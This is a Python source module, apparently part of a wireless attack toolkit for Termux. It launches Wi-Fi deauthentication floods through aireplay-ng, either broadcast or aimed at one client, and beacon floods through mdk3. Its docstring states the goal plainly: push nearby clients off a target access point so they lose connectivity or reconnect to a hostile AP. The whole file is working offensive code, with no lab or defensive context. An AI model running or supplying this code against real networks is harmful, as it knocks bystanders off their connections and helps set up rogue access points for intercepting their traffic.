"""Jammer / deauth attacks.

Goal: push nearby clients off a target AP (deny of service) so they reconnect
to a hostile AP or simply lose connectivity.

Engines (in order of preference):
  1. aireplay-ng --deauth   (aircrack-ng package; needs monitor mode)
  2. mdk3 deauth/beacon flood (if packaged for Termux)
Degraded mode without root/monitor: the attack is attempted anyway and the
failure is recorded clearly in the session log.
"""

import shutil

from .. import runner
from . import wps as wps_mod


def deauth(app, bssid: str, iface: str, client: str = None, duration: int = 0):
    """Run a deauth flood against bssid.

    client: specific victim MAC to deauth (optional; broadcast deauth
            kicks every client of the AP).
    duration: seconds; 0 = run until cancelled (Ctrl+C / menu exit).
    """
    session = app.session
    mode = "broadcast (all clients)" if not client else f"targeted ({client})"
    session.section(f"ATTACK: DEAUTH JAMMER - {mode}")
    session.kv("deauth_target", bssid)

    if not shutil.which("aireplay-ng"):
        session.event("deauth: aireplay-ng missing - run setup (menu 9)", "WARN")
        session.finding("jammer", "FAILED: aireplay-ng not installed")
        return False

    has_mon = wps_mod.ensure_monitor(app, iface)
    if not has_mon:
        session.event("deauth: proceeding without confirmed monitor mode - "
                      "aireplay-ng may fail on this device", "WARN")

    cmd = ["aireplay-ng", "--deauth", "0", "-a", bssid]
    if client:
        cmd += ["-c", client]
    cmd.append(iface)

    timeout = duration if duration and duration > 0 else None
    label = f"{duration}s" if timeout else "until stopped"
    session.event(f"deauth: flooding {bssid} for {label} ...")
    code, cancelled, _ = runner.run_stream(
        cmd, timeout=timeout,
        on_line=lambda ln: session.tool_line(ln),
    )
    if cancelled:
        session.event("deauth: stopped by user", "OK")
    session.finding("jammer",
                    f"deauth flood {'stopped by user' if cancelled else 'finished'} "
                    f"against {bssid} ({mode})")
    return True


def beacon_flood(app, iface: str, ssid: str = None):
    """Optional extra: beacon flood with mdk3 (creates fake AP noise)."""
    session = app.session
    if not shutil.which("mdk3"):
        session.event("beacon: mdk3 not available on this build - skipped", "WARN")
        return False
    cmd = ["mdk3", iface, "b"]
    if ssid:
        cmd += ["-n", ssid]
    session.event("beacon: mdk3 beacon flood running ...")
    code, cancelled, _ = runner.run_stream(
        cmd,
        on_line=lambda ln: session.tool_line(ln),
    )
    session.finding("jammer",
                    f"beacon flood {'stopped' if cancelled else 'finished'} on {iface}")
    return True
